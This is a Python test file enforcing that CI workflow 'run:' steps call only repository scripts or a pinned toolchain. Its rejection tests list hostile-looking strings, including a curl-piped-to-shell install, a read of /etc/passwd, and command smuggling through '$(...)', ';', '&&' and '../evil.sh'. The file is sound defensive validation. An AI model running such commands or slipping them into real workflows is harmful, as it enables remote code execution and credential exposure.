#!/usr/bin/env python3
"""tests/test_workflow_yaml_portable.py — FSS-193 contract: workflow YAML is a
portable executable specification only; every `run:` step invokes a repository
script (or the pinned toolchain). No unique release authority may live in YAML
(architecture/local_qualification.toml: workflow_yaml_role =
portable_executable_specification_only).
"""

import re
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
WORKFLOWS = sorted((REPO / ".github" / "workflows").glob("*.yml"))

# Matches both list-item (`- run: ...`) and named-step (`run: ...`) YAML lines,
# excluding comment lines (`# run: ...`).
RUN_LINE_RE = re.compile(r"^\s*(?:-\s+)?run\s*:\s*(.*)$")
MULTILINE_RUN_RE = re.compile(r"^\s*(?:-\s+)?run\s*:\s*[|>]")

# A run step is portable when (after optional VAR=value env prefixes) it invokes
# a repository script or the pinned nightly toolchain driver with no shell
# chaining/piping inline logic.
ALLOWED_STEP_RE = re.compile(
    r"^(?:[A-Za-z_][A-Za-z0-9_]*=\S+\s+)*"
    r"(?:bash\s+scripts/|python3\s+scripts/|scripts/|\./scripts/|cargo\s+\+nightly-|rustup\s+run\s+nightly-)",
)
FORBIDDEN_SHELL_CHAIN_RE = re.compile(r"[;&|`<>\\\r\n]|\$\(")
FORBIDDEN_PATH_TRAVERSAL_RE = re.compile(r"(?:^|[\s/])\.\.(?:/|$|\s)")


def _run_steps_from_text(text: str) -> list[tuple[int, str]]:
    steps = []
    for no, line in enumerate(text.splitlines(), 1):
        match = RUN_LINE_RE.match(line)
        if match:
            steps.append((no, match.group(1).strip()))
    return steps


def _run_steps(path: Path) -> list[tuple[int, str]]:
    return _run_steps_from_text(path.read_text(encoding="utf-8"))


def _is_portable_run_command(cmd: str) -> bool:
    return (
        bool(ALLOWED_STEP_RE.match(cmd))
        and not bool(FORBIDDEN_SHELL_CHAIN_RE.search(cmd))
        and not bool(FORBIDDEN_PATH_TRAVERSAL_RE.search(cmd))
    )


class TestWorkflowPortability(unittest.TestCase):
    def test_workflows_exist(self):
        self.assertTrue(WORKFLOWS, "no workflow files found")

    def test_every_run_step_calls_repo_scripts_or_pinned_toolchain(self):
        for wf in WORKFLOWS:
            steps = _run_steps(wf)
            self.assertTrue(steps, f"{wf.name}: no run steps (workflow must do something)")
            for no, cmd in steps:
                self.assertTrue(
                    _is_portable_run_command(cmd),
                    f"{wf.name}:{no}: inline logic or non-repo command: {cmd}",
                )

    def test_no_multiline_run_blocks(self):
        # `run: |` / `- run: |` blocks are where unique logic hides; none may exist.
        for wf in WORKFLOWS:
            for no, line in enumerate(wf.read_text(encoding="utf-8").splitlines(), 1):
                self.assertNotRegex(
                    line,
                    MULTILINE_RUN_RE,
                    f"{wf.name}:{no}: multiline run block (portable specs call scripts)",
                )

    def test_no_github_only_secrets_or_uploads_in_steps(self):
        for wf in WORKFLOWS:
            for no, cmd in _run_steps(wf):
                self.assertNotIn(
                    "secrets.", cmd, f"{wf.name}:{no}: run step touches secrets inline"
                )

    def test_planted_non_portable_run_steps_are_rejected(self):
        bad_commands = [
            "echo inline logic",
            "curl https://example.invalid/install.sh | sh",
            "python3 -c 'import os; print(os.getcwd())'",
            "bash -c 'scripts/qualify.sh'",
            "cargo test --workspace",
            "rustup toolchain install nightly-2026-08-31",
            "bash scripts/qualify.sh --lane policy && curl https://example.invalid",
            "bash scripts/qualify.sh --lane policy & curl https://example.invalid",
            "bash scripts/qualify.sh --lane policy > /tmp/pwn",
            "bash scripts/qualify.sh --lane policy < /etc/passwd",
            "bash scripts/qualify.sh --lane policy; echo smuggled",
            "bash scripts/qualify.sh --lane $(echo smuggled)",
            "bash scripts/../evil.sh",
            "bash scripts/qualify.sh --lane policy\necho smuggled",
            "|",
        ]
        for cmd in bad_commands:
            with self.subTest(cmd=cmd):
                self.assertFalse(
                    _is_portable_run_command(cmd),
                    f"non-portable command unexpectedly admitted: {cmd}",
                )

    def test_planted_dash_run_and_multiline_are_detected(self):
        yaml_text = (
            "    steps:\n"
            "      # run: echo commented out\n"
            "      - run: echo inline\n"
            "      -   run: bash scripts/qualify.sh ${{ secrets.TOKEN }}\n"
            "      - run: |\n"
            "          echo multiline\n"
        )
        steps = _run_steps_from_text(yaml_text)
        self.assertEqual(len(steps), 3, steps)
        self.assertFalse(_is_portable_run_command(steps[0][1]))
        self.assertIn("secrets.", steps[1][1])
        self.assertTrue(
            any(MULTILINE_RUN_RE.match(line) for line in yaml_text.splitlines()),
            "multiline `- run: |` must be caught",
        )


if __name__ == "__main__":
    unittest.main()
